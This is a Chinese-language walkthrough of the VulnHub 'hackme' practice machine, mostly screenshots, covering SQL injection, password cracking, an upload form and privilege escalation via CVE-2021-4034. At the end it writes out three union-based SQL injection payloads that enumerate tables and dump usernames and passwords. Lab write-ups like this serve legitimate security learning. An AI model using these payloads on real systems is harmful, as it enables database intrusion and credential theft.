---
title: "VulnHub · hackme"
published: 2024-10-11T13:31:00.000+00:00
description: "注册一个账号： 登录： 这里说来惭愧，又是因为懒病，放弃了手动注入，： 破解superadmin的密码： 登录superadmin，发现上传框： 2021-4034 SUID 补一下手动注入： Security ' union select"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

## 渗透

![](./img-03.webp)

注册一个账号：

登录：

![](./img-04.webp)

这里说来惭愧，又是因为懒病，放弃了手动注入，：

![](./img-05.webp)

破解superadmin的密码：

![](./img-06.webp)

![](./img-07.webp)

登录superadmin，发现上传框：

![](./img-08.webp)

![](./img-09.webp)

![](./img-10.webp)

## 提权

2021-4034

![](./img-11.webp)

SUID

![](./img-12.webp)

补一下手动注入：

Security ' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema="webapphacking"#

表名：webapphacking

books,users

![](./img-13.webp)

列名：

Security ' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users'#

USER,CURRENT_CONNECTIONS,TOTAL_CONNECTIONS,id,user,pasword,name,address

![](./img-14.webp)

Security ' union select 1,2,group_concat(USER,'\n',pasword) from users#

![](./img-15.webp)